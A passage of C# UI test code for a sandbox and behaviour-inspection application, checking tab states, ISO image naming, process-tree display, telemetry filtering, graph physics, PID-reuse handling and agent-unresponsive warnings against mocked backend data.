            viewModel.Sandboxes.SelectTabFoldersCommand.Execute(null);
            PumpUi(window);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.False(viewModel.Sandboxes.CanEditTemporarySharesLive);
            Assert.True(viewModel.Sandboxes.FoldersTabOpacity < 1.0);

            viewModel.Sandboxes.SelectSandboxById(TempRufusId);
            PumpUi(window);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.True(viewModel.Sandboxes.CanEditTemporarySharesLive);
            Assert.Equal(1.0, viewModel.Sandboxes.FoldersTabOpacity);

            // Compute tab on temp sandbox: dimmed & non-interactive with only top-level hint (no inline banner) + Light screenshot.
            viewModel.Sandboxes.SelectTabComputeCommand.Execute(null);
            PumpUi(window);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.True(viewModel.Sandboxes.ComputeTabOpacity < 1.0);
            Assert.False(viewModel.Sandboxes.CanEditPersistentOnlyFields);
            StackPanel dimmedComputePanel = Assert.Single(
                sandboxesView.GetVisualDescendants().OfType<StackPanel>(),
                sp => sp.IsEffectivelyVisible && sp.Opacity < 1.0 && !sp.IsHitTestVisible);
            Assert.Equal(viewModel.Sandboxes.ComputeTabOpacity, dimmedComputePanel.Opacity);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-sandboxes-temp-compute-light.png");

            // Snapshots tab on temp sandbox: centered unavailable empty-state card visible!
            viewModel.Sandboxes.SelectTabSnapshotsCommand.Execute(null);
            PumpUi(window);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.Contains(
                sandboxesView.GetVisualDescendants().OfType<TextBlock>(),
                tb => tb.IsEffectivelyVisible && string.Equals(tb.Text, Loc.Instance.SandboxesTempSnapshotsUnavailableTitle, StringComparison.Ordinal));

            // =========================================================================
            // 2. ISO Import Default Naming (Pure Base Image Build Across Library & OOBE)
            // =========================================================================
            backend.CustomIsoEditions =
            [
                new IsoEditionInfo(1, "Windows 11 Education", 16L * 1024 * 1024 * 1024, IsSupportedForRail: true),
                new IsoEditionInfo(2, "Windows 11 Pro", 16L * 1024 * 1024 * 1024, IsSupportedForRail: true),
            ];

            viewModel.NavigateBaseImagesCommand.Execute(null);
            viewModel.Library.ToggleImportIsoPanelCommand.Execute(null);
            viewModel.Library.IsoPath = @"C:\ISOs\Win11_24H2_EduPro.iso";
            await viewModel.Library.InspectIsoCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.Equal(2, viewModel.Library.IsoEditions.Count);
            Assert.Equal("Windows 11 Education", viewModel.Library.IsoEditions[0].ImageName);
            Assert.Equal("Windows 11 Pro", viewModel.Library.IsoEditions[1].ImageName);
            Assert.DoesNotContain("Education", viewModel.Library.NewImageNamePlaceholder, StringComparison.OrdinalIgnoreCase);
            Assert.Equal("Windows 11", viewModel.Library.NewImageNamePlaceholder);

            await viewModel.Library.BuildEditionCommand.ExecuteAsync(viewModel.Library.IsoEditions[1]);
            PumpUi(window);

            IpcRequest libraryBuildReq = backend.SentRequests.Last(r => r.Command == IpcCommands.BuildBaseImage);
            Assert.NotNull(libraryBuildReq.BuildBaseImage);
            Assert.Equal("Windows 11", libraryBuildReq.BuildBaseImage.Name);

            // Second inspect after "Windows 11" exists must increment cleanly to "Windows 11 (2)".
            viewModel.Library.ToggleImportIsoPanelCommand.Execute(null);
            viewModel.Library.IsoPath = @"C:\ISOs\Win11_24H2_EduPro.iso";
            await viewModel.Library.InspectIsoCommand.ExecuteAsync(null);
            Assert.Equal("Windows 11 (2)", viewModel.Library.NewImageNamePlaceholder);
            viewModel.Library.CloseImportIsoPanelCommand.Execute(null);
            PumpUi(window);

            // OnboardingViewModel Step 2 also sends a pure BuildBaseImage request without creating templates inline.
            int templateCountBeforeOnboardingBuild = viewModel.Library.Templates.Count;
            await viewModel.Onboarding.InspectIsoAsync(@"C:\ISOs\Win11_24H2_EduPro.iso");
            Assert.DoesNotContain("Education", viewModel.Onboarding.DefaultImageNamePlaceholder, StringComparison.OrdinalIgnoreCase);
            await viewModel.Onboarding.StartBuildCommand.ExecuteAsync(null);
            PumpUi(window);

            IpcRequest onboardingBuildReq = backend.SentRequests.Last(r => r.Command == IpcCommands.BuildBaseImage);
            Assert.NotNull(onboardingBuildReq.BuildBaseImage);
            Assert.Equal("Windows 11", onboardingBuildReq.BuildBaseImage.Name);
            Assert.Equal(templateCountBeforeOnboardingBuild, viewModel.Library.Templates.Count);

            // =========================================================================
            // 3. Inspector True Process Tree (Guides, Provenance, Collapse/Expand)
            // =========================================================================
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.SelectSandboxById(TempRufusId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            Assert.Equal(6, viewModel.Inspector.PagedProcesses.Count);
            Assert.Equal([0, 1, 2, 3, 3, 1], viewModel.Inspector.PagedProcesses.Select(r => r.Depth).ToArray());
            Assert.True(viewModel.Inspector.PagedProcesses[0].HasChildren);
            Assert.True(viewModel.Inspector.PagedProcesses[1].HasChildren);
            Assert.True(viewModel.Inspector.PagedProcesses[2].HasChildren);
            Assert.False(viewModel.Inspector.PagedProcesses[3].HasChildren);
            Assert.True(viewModel.Inspector.PagedProcesses[0].HasIcon);
            Assert.True(viewModel.Inspector.PagedProcesses[1].HasIcon);
            Assert.True(viewModel.Inspector.PagedProcesses[3].HasIcon);

            // ProcessTreeGuideControl present in visual tree at depth 3.
            List<ProcessTreeGuideControl> guideControls = inspectorView
                .GetVisualDescendants()
                .OfType<ProcessTreeGuideControl>()
                .Where(g => g.IsEffectivelyVisible)
                .ToList();
            Assert.NotEmpty(guideControls);
            Assert.Contains(guideControls, g => g.Depth == 3);

            // CreationMethod provenance tags ("远程线程" / "WMI") rendered visibly.
            InspectorProcessRow remoteThreadRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 4100);
            InspectorProcessRow wmiRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 4200);
            Assert.Equal("远程线程", remoteThreadRow.ProvenanceLabel);
            Assert.True(remoteThreadRow.IsProvenanceDanger);
            Assert.Equal("WMI", wmiRow.ProvenanceLabel);
            Assert.True(wmiRow.IsProvenanceWarn);
            Assert.Contains(
                inspectorView.GetVisualDescendants().OfType<TextBlock>(),
                tb => tb.IsEffectivelyVisible && string.Equals(tb.Text, "远程线程", StringComparison.Ordinal));
            Assert.Contains(
                inspectorView.GetVisualDescendants().OfType<TextBlock>(),
                tb => tb.IsEffectivelyVisible && string.Equals(tb.Text, "WMI", StringComparison.Ordinal));

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-inspector-truetree-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-inspector-truetree-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Collapse cmd.exe (PID 2100) -> 3 descendants hidden & badge shows +3.
            InspectorProcessRow cmdRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 2100);
            viewModel.Inspector.ToggleProcessNodeExpandCommand.Execute(cmdRow);
            PumpUi(window);

            Assert.Equal(3, viewModel.Inspector.PagedProcesses.Count);
            Assert.DoesNotContain(viewModel.Inspector.PagedProcesses, r => r.ProcessId is 3100 or 4100 or 4200);
            InspectorProcessRow collapsedCmd = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 2100);
            Assert.True(collapsedCmd.IsCollapsed);
            Assert.Equal(3, collapsedCmd.HiddenDescendantCount);
            Assert.True(collapsedCmd.HasCollapsedDescendants);
            Assert.Equal("+3", collapsedCmd.CollapsedCountBadgeText);

            // Expand back -> all 6 rows restored.
            viewModel.Inspector.ToggleProcessNodeExpandCommand.Execute(collapsedCmd);
            PumpUi(window);
            Assert.Equal(6, viewModel.Inspector.PagedProcesses.Count);

            // CollapseAllProcesses / ExpandAllProcesses commands.
            Assert.True(viewModel.Inspector.CanCollapseAllProcesses);
            viewModel.Inspector.CollapseAllProcessesCommand.Execute(null);
            PumpUi(window);
            Assert.Single(viewModel.Inspector.PagedProcesses);
            Assert.Equal(5, viewModel.Inspector.PagedProcesses[0].HiddenDescendantCount);
            Assert.True(viewModel.Inspector.CanExpandAllProcesses);

            viewModel.Inspector.ExpandAllProcessesCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(6, viewModel.Inspector.PagedProcesses.Count);
            Assert.False(viewModel.Inspector.CanExpandAllProcesses);

            // =========================================================================
            // 4. Inspector Single-Column Popover & Global Multi-Condition Filtering
            // =========================================================================
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(6, viewModel.Inspector.PagedFiles.Count);

            // Open single-column header filter popover on Files -> Action and check "Created".
            Button actionFilterBtn = inspectorView
                .GetVisualDescendants()
                .OfType<Button>()
                .Single(b => string.Equals(b.Tag as string, "File:Action", StringComparison.Ordinal));
            Popup? columnFilterPopover = inspectorView.FindControl<Popup>("ColumnFilterPopover");
            Assert.NotNull(columnFilterPopover);
            columnFilterPopover.PlacementTarget = actionFilterBtn;

            viewModel.Inspector.OpenColumnFilter(TelemetryPageTab.Files, "Action");
            Assert.True(viewModel.Inspector.IsColumnFilterPopoverOpen);
            InspectorColumnPopoverCheckItem createdOption = Assert.Single(
                viewModel.Inspector.ColumnFilterEnumItems,
                opt => string.Equals(opt.Value, "Created", StringComparison.OrdinalIgnoreCase));
            createdOption.IsChecked = true;
            PumpUi(window);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-inspector-col-popover-light.png");

            // Apply single-column filter -> IsFileColActionFiltered == true, ActiveTabFilterCount == 1, chips bar visible!
            viewModel.Inspector.ApplyColumnFilterCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.False(viewModel.Inspector.IsColumnFilterPopoverOpen);
            Assert.True(viewModel.Inspector.IsFileColActionFiltered);
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.Equal(1, viewModel.Inspector.ActiveTabFilterCount);
            Assert.Equal(3, viewModel.Inspector.PagedFiles.Count);
            Assert.All(viewModel.Inspector.PagedFiles, f => Assert.Equal("Created", f.RawAction));
            CaptureIfRequested(window, screenshotDir, "r4-inspector-filter-chips-light.png");

            // Open Global Multi-Condition Filter Dialog, add second condition (Path Contains AppData), capture Light & Dark!
            viewModel.Inspector.OpenGlobalFilterDialogCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsFilterDialogOpen);
            Assert.Single(viewModel.Inspector.DraftFilterRules);

            viewModel.Inspector.AddDraftFilterRuleCommand.Execute(null);
            Assert.Equal(2, viewModel.Inspector.DraftFilterRules.Count);
            InspectorFilterRuleRow secondRule = viewModel.Inspector.DraftFilterRules[1];
            secondRule.SelectedField = secondRule.AvailableFields.Single(
                f => string.Equals(f.FieldKey, "Path", StringComparison.OrdinalIgnoreCase));
            secondRule.SelectedOperator = secondRule.AvailableOperators.Single(
                o => o.Operator == TelemetryFilterOperator.Contains);
            secondRule.ValueText = "AppData";
            PumpUi(window);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-inspector-filter-dialog-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-inspector-filter-dialog-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Apply AND filter -> strictly matches BOTH Action == Created AND Path Contains AppData (2 rows).
            viewModel.Inspector.ApplyGlobalFilterDialogCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.False(viewModel.Inspector.IsFilterDialogOpen);
            Assert.Equal(2, viewModel.Inspector.ActiveTabFilterCount);
            Assert.True(viewModel.Inspector.IsActiveTabFilterLogicAnd);
            Assert.True(viewModel.Inspector.IsFileColActionFiltered);
            Assert.True(viewModel.Inspector.IsFileColPathFiltered);
            Assert.Equal(2, viewModel.Inspector.PagedFiles.Count);
            Assert.All(viewModel.Inspector.PagedFiles, f =>
            {
                Assert.Equal("Created", f.RawAction);
                Assert.Contains("AppData", f.Path, StringComparison.OrdinalIgnoreCase);
            });

            // Toggle AND -> OR -> results broaden from 2 to 4 rows!
            viewModel.Inspector.ToggleActiveTabFilterLogicCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsActiveTabFilterLogicOr);
            Assert.Equal(4, viewModel.Inspector.PagedFiles.Count);
            Assert.All(viewModel.Inspector.PagedFiles, f => Assert.True(
                string.Equals(f.RawAction, "Created", StringComparison.OrdinalIgnoreCase)
                || f.Path.Contains("AppData", StringComparison.OrdinalIgnoreCase)));

            // Remove first chip (Action = Created) -> leaves Path Contains AppData (3 rows).
            viewModel.Inspector.RemoveFilterChipCommand.Execute(viewModel.Inspector.ActiveTabFilterChips[0]);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.Equal(1, viewModel.Inspector.ActiveTabFilterCount);
            Assert.False(viewModel.Inspector.IsFileColActionFiltered);
            Assert.True(viewModel.Inspector.IsFileColPathFiltered);
            Assert.Equal(3, viewModel.Inspector.PagedFiles.Count);
            Assert.All(viewModel.Inspector.PagedFiles, f => Assert.Contains("AppData", f.Path, StringComparison.OrdinalIgnoreCase));

            // Clear all active tab filters -> restores all 6 rows cleanly.
            viewModel.Inspector.ClearActiveTabFiltersCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.False(viewModel.Inspector.HasActiveTabFilters);
            Assert.Equal(0, viewModel.Inspector.ActiveTabFilterCount);
            Assert.Equal(6, viewModel.Inspector.PagedFiles.Count);

            // =========================================================================
            // 5. VT-Graph Real-Time Collision Push-Away Physics
            // =========================================================================
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            Assert.True(graphCanvas.IsEffectivelyVisible);
            Assert.NotNull(graphCanvas.Graph);
            Assert.True(graphCanvas.Graph.Nodes.Count >= 4);

            // Select root process node (centered) and another node clear of top overlay bars and right detail drawer.
            BehaviorGraphNode nodeA = graphCanvas.Graph.Nodes.First(n => n.Kind == BehaviorGraphNodeKind.Process && n.IsRoot);
            BehaviorGraphNode nodeB = graphCanvas.Graph.Nodes.FirstOrDefault(
                    n => !ReferenceEquals(n, nodeA)
                        && n.CurrentPosition.Y > 80.0
                        && n.CurrentPosition.X < Math.Max(200.0, graphCanvas.Bounds.Width - 360.0))
                ?? graphCanvas.Graph.Nodes.First(n => !ReferenceEquals(n, nodeA) && n.CurrentPosition.Y > 80.0);

            Point nodeBOrigBase = nodeB.BasePosition;
            Point? canvasOrigin = graphCanvas.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(canvasOrigin);

            Point startScreen = canvasOrigin.Value + graphCanvas.WorldToScreen(nodeA.CurrentPosition);
            Point targetScreen = canvasOrigin.Value + graphCanvas.WorldToScreen(nodeBOrigBase);

            window.MouseDown(startScreen, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            // Drag nodeA directly onto nodeB's original coordinates so elliptical collision physics pushes nodeB away!
            for (int step = 1; step <= 16; step++)
            {
                double t = Math.Min(1.0, step / 4.0);
                double jitterX = step > 4 ? (step % 2 == 0 ? 0.5 : -0.5) : 0.0;
                Point movePt = new(
                    startScreen.X + ((targetScreen.X - startScreen.X) * t) + jitterX,
                    startScreen.Y + ((targetScreen.Y - startScreen.Y) * t));
                window.MouseMove(movePt, RawInputModifiers.None);
                PumpUi(window);
            }

            window.MouseUp(targetScreen, MouseButton.Left, RawInputModifiers.None);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            for (int settle = 0; settle < 8; settle++)
            {
                Thread.Sleep(20);
                PumpUi(window);
            }

            double pushedDx = nodeB.BasePosition.X - nodeBOrigBase.X;
            double pushedDy = nodeB.BasePosition.Y - nodeBOrigBase.Y;
            double pushedDist = Math.Sqrt((pushedDx * pushedDx) + (pushedDy * pushedDy));
            Assert.True(
                pushedDist >= 30.0,
                $"Expected VT-Graph physics to push {nodeB.Id} away from {nodeBOrigBase}, moved only {pushedDist:F1}px to {nodeB.BasePosition}.");

            double sepDx = nodeB.BasePosition.X - nodeA.BasePosition.X;
            double sepDy = nodeB.BasePosition.Y - nodeA.BasePosition.Y;
            double finalSeparation = Math.Sqrt((sepDx * sepDx) + (sepDy * sepDy));
            Assert.True(
                finalSeparation >= 60.0,
                $"Expected {nodeA.Id} and {nodeB.Id} to separate without overlap (>= 60px), got {finalSeparation:F1}px.");

            // =========================================================================
            // 6. PID-Reuse Identity Preservation (Graph, Selection, Table Locate)
            // =========================================================================
            DateTimeOffset reuseBase = DateTimeOffset.UtcNow.AddMinutes(-2);
            backend.SetTelemetry(ReviewSandboxId, new SandboxTelemetrySnapshot(
                SandboxId: ReviewSandboxId,
                SandboxName: "7-Zip Review Lab",
                IsRunning: true,
                CanOfflineScan: false,
                HasOfflineScan: false,
                LastOfflineScanUtc: null,
                Processes:
                [
                    new TelemetryProcessRecord(
                        ProcessId: 5000,
                        ParentProcessId: 0,
                        ImageName: "launcher.exe",
                        ImagePath: @"C:\Tools\launcher.exe",
                        CommandLine: "launcher.exe",
                        StartedAtUtc: reuseBase,
                        ExitedAtUtc: null,
                        ExitCode: null,
                        IsAlive: true,
                        IsTrackedRoot: true,
                        ProcessStartKey: 7000,
                        ParentProcessStartKey: 0),
                    new TelemetryProcessRecord(
                        ProcessId: 5555,
                        ParentProcessId: 5000,
                        ImageName: "worker_old.exe",
                        ImagePath: @"C:\Tools\worker_old.exe",
                        CommandLine: "worker_old.exe",
                        StartedAtUtc: reuseBase.AddSeconds(2),
                        ExitedAtUtc: reuseBase.AddSeconds(5),
                        ExitCode: 0,
                        IsAlive: false,
                        IsTrackedRoot: false,
                        ProcessStartKey: 7001,
                        ParentProcessStartKey: 7000),
                    new TelemetryProcessRecord(
                        ProcessId: 5555,
                        ParentProcessId: 5000,
                        ImageName: "worker_new.exe",
                        ImagePath: @"C:\Tools\worker_new.exe",
                        CommandLine: "worker_new.exe",
                        StartedAtUtc: reuseBase.AddSeconds(10),
                        ExitedAtUtc: null,
                        ExitCode: null,
                        IsAlive: true,
                        IsTrackedRoot: false,
                        ProcessStartKey: 7002,
                        ParentProcessStartKey: 7000),
                    new TelemetryProcessRecord(
                        ProcessId: 5600,
                        ParentProcessId: 5555,
                        ImageName: "payload.exe",
                        ImagePath: @"C:\Tools\payload.exe",
                        CommandLine: "payload.exe",
                        StartedAtUtc: reuseBase.AddSeconds(12),
                        ExitedAtUtc: null,
                        ExitCode: null,
                        IsAlive: true,
                        IsTrackedRoot: false,
                        ProcessStartKey: 7003,
                        ParentProcessStartKey: 7002),
                ],
                Files: [],
                Registry: [],
                Network: [],
                LastSequence: 10,
                ProcessIconsBase64: new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)));

            viewModel.Inspector.SelectSandboxById(ReviewSandboxId);
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            Assert.NotNull(viewModel.Inspector.GraphModel);
            BehaviorGraphNode oldIncarnationNode = Assert.Single(
                viewModel.Inspector.GraphModel.Nodes,
                n => string.Equals(n.Id, "proc:k:7001", StringComparison.Ordinal));
            BehaviorGraphNode newIncarnationNode = Assert.Single(
                viewModel.Inspector.GraphModel.Nodes,
                n => string.Equals(n.Id, "proc:k:7002", StringComparison.Ordinal));
            Assert.Equal("worker_old.exe", oldIncarnationNode.Label);
            Assert.Equal("worker_new.exe", newIncarnationNode.Label);
            Assert.Contains(
                viewModel.Inspector.GraphModel.Edges,
                e => string.Equals(e.SourceId, "proc:k:7002", StringComparison.Ordinal)
                    && string.Equals(e.TargetId, "proc:k:7003", StringComparison.Ordinal));

            // Select the second PID-5555 incarnation on Graph and locate it in ProcessTree.
            viewModel.Inspector.SelectGraphNode(newIncarnationNode);
            PumpUi(window);
            Assert.NotNull(viewModel.Inspector.SelectedDetail);
            Assert.Equal("proc:k:7002", viewModel.Inspector.SelectedDetail.ItemKey);

            await viewModel.Inspector.ViewSelectedDetailInTableCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.Equal(InspectorTab.ProcessTree, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.IsTabProcessTree);
            Assert.Null(viewModel.Inspector.SelectedDetail);
            InspectorProcessRow selectedOld = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.NodeKey == "proc:k:7001");
            InspectorProcessRow selectedNew = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.NodeKey == "proc:k:7002");
            Assert.False(selectedOld.IsSelected);
            Assert.True(selectedNew.IsSelected);

            AssertNoJargonInVisibleText(inspectorView);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task Round10GuestAgentUnresponsiveUiUpdatesHomeSandboxesInspectorAndNotifiesOnce()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);

        DateTimeOffset now = DateTimeOffset.UtcNow;
        const string tempEphemeralId = "eph-temp-unresponsive";

        SandvisorStateDocument seedState = CreateSeedState(SandvisorLocalizer.EnglishLanguageCode);
        // Disable monitoring on ReviewSandboxId so we also verify ShowAgentUnresponsiveBanner suppresses ShowMonitoringDisabledBanner.
        List<SandboxProfile> updatedProfiles = [.. seedState.Sandboxes];
        int reviewIdx = updatedProfiles.FindIndex(static s => string.Equals(s.Id, ReviewSandboxId, StringComparison.OrdinalIgnoreCase));
        Assert.True(reviewIdx >= 0);
        updatedProfiles[reviewIdx] = updatedProfiles[reviewIdx] with { EnableBehaviorMonitoring = false };
        seedState = seedState with { Sandboxes = updatedProfiles };

        var unresponsivePersistent = new RunningSandboxInfo(
            SandboxId: ReviewSandboxId,
            ComputeSystemId: "vm-review-unresponsive",
            Name: "7-Zip Review Lab",
            LifecycleMode: LifecycleMode.Persistent,
            State: SandboxInstanceState.Running,
            ActiveWindowCount: 1,
            ActiveProcessCount: 1,
            LocalRdpTunnelPort: 54011,
            BorderAccentHex: "#0066CC",
            GuestUsername: SandvisorConstants.DefaultGuestUsername,
            ProtectedPasswordBase64: null,
            StartedAtUtc: now,
            NetworkMode: NetworkIsolationMode.InternetOnly,
            TemplateId: CleanTemplateId,
            CanSaveState: true,
            HasPlan9Device: true,
            IsTelemetryEnabled: false,
            AgentHealth: GuestAgentHealth.Unresponsive);

        var unresponsiveTemporary = new RunningSandboxInfo(
            SandboxId: tempEphemeralId,
            ComputeSystemId: "vm-temp-unresponsive",
            Name: "rufus-4.15.exe",
            LifecycleMode: LifecycleMode.Ephemeral,
            State: SandboxInstanceState.Running,
            ActiveWindowCount: 1,
            ActiveProcessCount: 1,
            LocalRdpTunnelPort: 54012,
            BorderAccentHex: "#0F766E",
            GuestUsername: SandvisorConstants.DefaultGuestUsername,
            ProtectedPasswordBase64: null,
            StartedAtUtc: now,
            NetworkMode: NetworkIsolationMode.InternetOnly,
            TemplateId: CleanTemplateId,
            CanSaveState: false,
            HasPlan9Device: true,
            IsTelemetryEnabled: true,
            AgentHealth: GuestAgentHealth.Unresponsive);

        var initialProcess = new TelemetryProcessRecord(
            ProcessId: 1001,
            ParentProcessId: 400,
            ImageName: "7zFM.exe",
            ImagePath: @"C:\Program Files\7-Zip\7zFM.exe",
            CommandLine: "\"C:\\Program Files\\7-Zip\\7zFM.exe\"",
            StartedAtUtc: now.AddMinutes(-2),
            ExitedAtUtc: null,
            ExitCode: null,
            IsAlive: true,
            IsTrackedRoot: true,
            Source: TelemetrySource.LiveKernel,
            ProcessStartKey: 1001001);

        var initialExtractableFile = new TelemetryFileEvent(
            Sequence: 1,
            TimestampUtc: now.AddMinutes(-1),
            ProcessId: 1001,
            ProcessName: "7zFM.exe",
            Action: "Created",
            Path: @"C:\Users\admin\Desktop\extracted-sample.bin",
            SizeBytes: 8192,
            Sha256: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            CanExtract: true,
            Source: TelemetrySource.LiveKernel);

        var initialTelemetry = new SandboxTelemetrySnapshot(
            SandboxId: ReviewSandboxId,
            SandboxName: "7-Zip Review Lab",
            IsRunning: true,
            CanOfflineScan: true,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes: [initialProcess],
            Files: [initialExtractableFile],
            Registry: [],
            Network: [],
            LastSequence: 10,
            IsMonitoringEnabled: false,
            AgentHealth: GuestAgentHealth.Unresponsive);

        var backend = new RecordingBackendClient(seedState, [unresponsivePersistent, unresponsiveTemporary]);
        backend.SetTelemetry(ReviewSandboxId, initialTelemetry);

        using var rail = new RecordingRailSessionController();
        var nativeNotifications = new RecordingNativeNotificationService
        {
            IsMainWindowFocused = false,
        };
        using var viewModel = new MainViewModel(backend, rail, nativeNotifications);
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);

        try
        {
            window.Show();
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. One-shot native warning notifications emitted when main window is hidden, never duplicated on next poll.
            Assert.Equal(2, nativeNotifications.Notifications.Count);
            RecordedNativeNotification persistentNotif = Assert.Single(
                nativeNotifications.Notifications,
                static n => string.Equals(n.SandboxIdToOpen, ReviewSandboxId, StringComparison.OrdinalIgnoreCase));
            Assert.Equal(NativeNotificationSeverity.Warning, persistentNotif.Severity);
            Assert.Equal(Loc.FormatApp("Notify.AgentUnresponsiveTitle", "7-Zip Review Lab"), persistentNotif.Title);
            Assert.Equal(Loc.Instance.NotifyAgentUnresponsiveBody, persistentNotif.Message);

            RecordedNativeNotification tempNotif = Assert.Single(
                nativeNotifications.Notifications,
                static n => string.Equals(n.SandboxIdToOpen, tempEphemeralId, StringComparison.OrdinalIgnoreCase));
            Assert.Equal(NativeNotificationSeverity.Warning, tempNotif.Severity);
            Assert.Equal(Loc.FormatApp("Notify.AgentUnresponsiveTitle", "rufus-4.15.exe"), tempNotif.Title);

            await viewModel.RefreshStateAsync();
            PumpUi(window);
            Assert.Equal(2, nativeNotifications.Notifications.Count);

            // 2. Home rows reflect unresponsive state cleanly for both persistent and temporary ephemeral sandboxes.
            foreach (string id in new[] { ReviewSandboxId, tempEphemeralId })
            {
                HomeSandboxRowViewModel row = Assert.Single(
                    viewModel.HomeSandboxes,
                    r => string.Equals(r.SandboxId, id, StringComparison.OrdinalIgnoreCase));
                Assert.True(row.IsAgentUnresponsive);
                Assert.True(row.IsDotWarn);
                Assert.False(row.IsDotOn);
                Assert.True(row.ShowAgentOfflineIcon);
                Assert.False(row.CanOpenFile);
                Assert.Equal(Loc.Instance.AgentForceStopTooltip, row.StopTooltip);
            }

            // 3. Sandboxes view: persistent shows Restart + Force Stop; temporary hides Restart; live agent actions disabled.
            viewModel.NavigateSandboxesCommand.Execute(null);
            PumpUi(window);

            viewModel.Sandboxes.SelectSandboxById(ReviewSandboxId);
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.IsSelectedSandboxAgentUnresponsive);
            Assert.True(viewModel.Sandboxes.ShowSelectedAgentUnresponsiveBanner);
            Assert.True(viewModel.Sandboxes.ShowAgentRestartButton);
            Assert.False(viewModel.Sandboxes.CanHibernateSelected);
            Assert.False(viewModel.Sandboxes.CanToggleBehaviorMonitoring);
            Assert.False(viewModel.Sandboxes.CanEditLiveShares);
            Assert.False(viewModel.Sandboxes.CanLaunchSelected);
            Assert.True(viewModel.Sandboxes.CanStopSelected);
            Assert.Equal(Loc.Instance.AgentForceStopTooltip, viewModel.Sandboxes.StopTooltip);

            SandboxesView sandboxesView = FindSingleDescendant<SandboxesView>(window);
            Border? sandboxBanner = sandboxesView.FindControl<Border>("AgentUnresponsiveBanner");
            Assert.NotNull(sandboxBanner);
            Assert.True(sandboxBanner.IsVisible);

            viewModel.Sandboxes.SelectSandboxById(tempEphemeralId);
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.IsSelectedSandboxTemporary);
            Assert.True(viewModel.Sandboxes.ShowSelectedAgentUnresponsiveBanner);
            Assert.False(viewModel.Sandboxes.ShowAgentRestartButton);
            Assert.Equal(Loc.Instance.AgentBannerTemporaryDesc, viewModel.Sandboxes.SelectedAgentUnresponsiveBannerDesc);
            Assert.False(viewModel.Sandboxes.CanHibernateSelected);
            Assert.False(viewModel.Sandboxes.CanToggleBehaviorMonitoring);
            Assert.False(viewModel.Sandboxes.CanEditLiveShares);
            Assert.Equal(Loc.Instance.AgentForceStopTooltip, viewModel.Sandboxes.StopTooltip);

            // 4. Inspector view: shows AgentUnresponsiveBanner (suppressing MonitoringDisabledBanner), disables live extract/dump,
            //    keeps historical rows visible, and reloads the active table page when restarted/healthy with a new process.
            viewModel.NavigateInspectorCommand.Execute(null);
